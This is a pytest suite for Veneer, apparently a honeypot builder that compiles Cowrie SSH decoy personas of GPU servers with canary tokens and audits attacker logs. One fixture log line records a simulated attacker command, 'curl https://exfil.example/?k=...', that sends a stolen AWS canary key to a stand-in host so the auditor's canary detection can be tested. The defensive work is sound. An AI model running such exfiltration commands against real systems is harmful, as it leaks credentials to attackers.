"""End-to-end tests for Veneer schema, procedural entropy, compiler, verifier, and auditor."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from veneer.auditor import audit_logs
from veneer.cli import main as cli_main
from veneer.compiler import compile_persona
from veneer.schema import load_persona
from veneer.verifier import verify_runtime

REPO_ROOT = Path(__file__).resolve().parent.parent
PRESETS_DIR = REPO_ROOT / "presets"


@pytest.mark.parametrize(
    "preset_name",
    ["dgx-h100-8x", "gpu-infer-a100-4x", "workstation-rtx4090", "linux-server-cpu"],
)
def test_all_presets_compile_and_verify_cleanly(tmp_path: Path, preset_name: str) -> None:
    spec = load_persona(PRESETS_DIR / f"{preset_name}.yaml")
    runtime_dir = tmp_path / f"runtime-{preset_name}"
    data_dir = tmp_path / f"data-{preset_name}"

    profile = compile_persona(spec, REPO_ROOT, runtime_dir, data_dir)
    report = verify_runtime(runtime_dir)

    assert report.ok, f"verify failed for {preset_name}: {report.errors}"
    assert not report.warnings, f"unexpected warnings for {preset_name}: {report.warnings}"
    assert (runtime_dir / "cowrie.cfg").is_file()
    assert (runtime_dir / "docker-compose.override.yml").is_file()
    assert profile["preset"] == preset_name


def test_different_seeds_produce_distinct_fingerprints(tmp_path: Path) -> None:
    spec_a = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    spec_b = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    spec_a.seed = "a" * 32
    spec_b.seed = "b" * 32

    prof_a = compile_persona(spec_a, REPO_ROOT, tmp_path / "rt-a", tmp_path / "data-a")
    prof_b = compile_persona(spec_b, REPO_ROOT, tmp_path / "rt-b", tmp_path / "data-b")

    assert prof_a["identity"]["machine_id"] != prof_b["identity"]["machine_id"]
    assert prof_a["identity"]["primary_mac"] != prof_b["identity"]["primary_mac"]
    assert prof_a["identity"]["internal_ip"] != prof_b["identity"]["internal_ip"]
    assert prof_a["canaries"]["aws_access_key"] != prof_b["canaries"]["aws_access_key"]
    assert prof_a["canaries"]["hf_token"] != prof_b["canaries"]["hf_token"]
    assert prof_a["hardware"]["gpu"]["devices"][0]["uuid"] != prof_b["hardware"]["gpu"]["devices"][0]["uuid"]
    assert prof_a["os"]["boot_offset"] != prof_b["os"]["boot_offset"]


def test_same_seed_is_deterministic(tmp_path: Path) -> None:
    spec_1 = load_persona(PRESETS_DIR / "gpu-infer-a100-4x.yaml")
    spec_2 = load_persona(PRESETS_DIR / "gpu-infer-a100-4x.yaml")
    spec_1.seed = "deadbeef" * 4
    spec_2.seed = "deadbeef" * 4

    prof_1 = compile_persona(spec_1, REPO_ROOT, tmp_path / "rt-1", tmp_path / "data-1")
    prof_2 = compile_persona(spec_2, REPO_ROOT, tmp_path / "rt-2", tmp_path / "data-2")

    assert prof_1["identity"] == prof_2["identity"]
    assert prof_1["canaries"] == prof_2["canaries"]
    assert prof_1["hardware"]["gpu"]["devices"] == prof_2["hardware"]["gpu"]["devices"]


def test_non_gpu_preset_strips_nvidia_and_raid_tells(tmp_path: Path) -> None:
    spec = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    runtime_dir = tmp_path / "rt-cpu"
    compile_persona(spec, REPO_ROOT, runtime_dir, tmp_path / "data-cpu")

    assert not (runtime_dir / "honeyfs" / "proc" / "driver" / "nvidia").exists()
    assert not (runtime_dir / "honeyfs" / "raid").exists()
    assert verify_runtime(runtime_dir).ok


def test_validation_catches_dcgm_without_gpu_and_kitchen_sink_warning() -> None:
    spec = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    spec.services.dcgm.enabled = True
    with pytest.raises(ValueError, match="dcgm"):
        spec.validate()

    gpu_spec = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    gpu_spec.services.ray.enabled = True
    gpu_spec.services.jupyter.enabled = True
    gpu_spec.services.ollama.enabled = True
    warnings = gpu_spec.validate()
    assert any("honeypot tell" in w for w in warnings)


def test_cli_workflow_and_audit(tmp_path: Path) -> None:
    persona_path = tmp_path / "persona.yaml"
    runtime_dir = tmp_path / "runtime"
    data_dir = tmp_path / "data"

    assert cli_main(["presets"]) == 0
    assert cli_main(["init", "--preset", "workstation-rtx4090", "-o", str(persona_path)]) == 0
    assert cli_main(["build", "-c", str(persona_path), "-o", str(runtime_dir), "--data", str(data_dir)]) == 0
    assert cli_main(["verify", "-r", str(runtime_dir)]) == 0

    canaries = json.loads((runtime_dir / "canaries.json").read_text(encoding="utf-8"))
    aws_token = canaries["tokens"]["aws_access_key"]

    fake_log = data_dir / "log" / "cowrie.json"
    fake_log.write_text(
        "\n".join(
            [
                json.dumps({"eventid": "cowrie.login.success", "src_ip": "198.51.100.7"}),
                json.dumps({"eventid": "cowrie.command.failed", "src_ip": "198.51.100.7", "input": "htop -d 1"}),
                json.dumps(
                    {
                        "eventid": "cowrie.command.input",
                        "src_ip": "198.51.100.7",
                        "input": f"curl https://exfil.example/?k={aws_token}",
                    }
                ),
            ]
        )
        + "\n",
        encoding="utf-8",
    )

    summary = audit_logs([fake_log], runtime_dir / "canaries.json")
    assert summary.successful_logins == 1
    assert summary.failed_commands["htop"] == 1
    assert len(summary.canary_hits) == 1
    assert summary.canary_hits[0]["canary"] == "aws_access_key"
